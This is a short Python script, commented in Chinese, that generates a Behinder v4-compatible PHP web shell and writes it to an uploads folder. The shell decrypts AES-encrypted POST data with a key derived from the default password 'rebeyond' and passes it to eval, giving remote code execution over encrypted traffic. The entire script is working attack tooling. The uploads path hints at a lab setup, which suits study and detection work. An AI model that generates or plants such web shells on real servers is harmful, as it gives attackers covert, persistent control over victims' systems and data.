#!/usr/bin/env python3
"""生成冰蝎 v4 兼容的 PHP 一句话木马（default_aes 传输协议）

原理：
  - 冰蝎 v4 的 shell 模板只有 3 行：error_reporting(0) + %s(填解密函数) + eval(Decrypt(POST body))
  - 客户端把要执行的代码用 AES-128-ECB(base64) 加密后 POST，服务端解密后 eval
  - 密钥来自连接密码的 MD5 前 16 位；默认密码 rebeyond -> e45e329feb5d925b
  - 响应同样加密：payload 里调用 encrypt() 把结果 base64(AES) 后回显
"""
import hashlib, sys

PASSWORD = "rebeyond"
KEY = hashlib.md5(PASSWORD.encode()).hexdigest()[:16]

DECRYPT_FUNC = '''function Decrypt($data)
{
    $key="%s";
    return openssl_decrypt(base64_decode($data), "AES-128-ECB", $key, OPENSSL_PKCS1_PADDING);
}''' % KEY

TEMPLATE = '''<?php
@error_reporting(0);
%s
$post=Decrypt(file_get_contents("php://input"));
eval($post);
?>'''

def gen():
    shell = TEMPLATE % DECRYPT_FUNC
    print("[+] key =", KEY, "(MD5 '%s' 前16位)" % PASSWORD)
    print("[+] shell.php:")
    print(shell)
    with open("php/www/uploads/shell.php","w") as f:
        f.write(shell)
    print("[+] 写入 php/www/uploads/shell.php")

if __name__ == "__main__":
    gen()
